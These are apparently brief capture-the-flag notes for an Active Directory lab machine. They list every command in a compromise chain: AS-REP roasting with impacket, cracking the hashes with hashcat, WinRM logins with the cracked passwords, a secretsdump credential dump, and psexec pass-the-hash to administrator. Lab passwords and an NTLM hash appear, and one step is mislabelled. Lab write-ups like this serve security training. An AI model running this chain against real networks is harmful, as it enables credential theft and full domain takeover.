literally same as forest but had to create user list using 
username-anarchy

└─$ git clone https://github.com/urbanadventurer/username-anarchy.git                                                              
└─$ impacket-GetNPUsers -no-pass -usersfile users1.txt -request -outputfile asreps.txt -dc-ip 10.129.95.180 EGOTISTICAL-BANK.LOCAL/

└─$  hashcat -m 18200 asreps.txt /usr/share/wordlists/rockyou.txt                                                                  
### then winrm 
└─$ evil-winrm -i 10.129.95.180 -u fsmith -p Thestrokes23        

### winpeas -> 

EGOTISTICALBANK
EGOTISTICALBANK\svc_loanmanager
Moneymakestheworldgoround!

Remember to check the username:

└─$ evil-winrm -i 10.129.95.180 -u svc_loanmgr -p Moneymakestheworldgoround!

## as rep roasting ->

└─$ impacket-secretsdump EGOTISTICALBANK.LOCAL/svc_loanmgr@10.129.95.180                                              
└─$ impacket-psexec administrator@10.129.95.180 -hashes aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e 
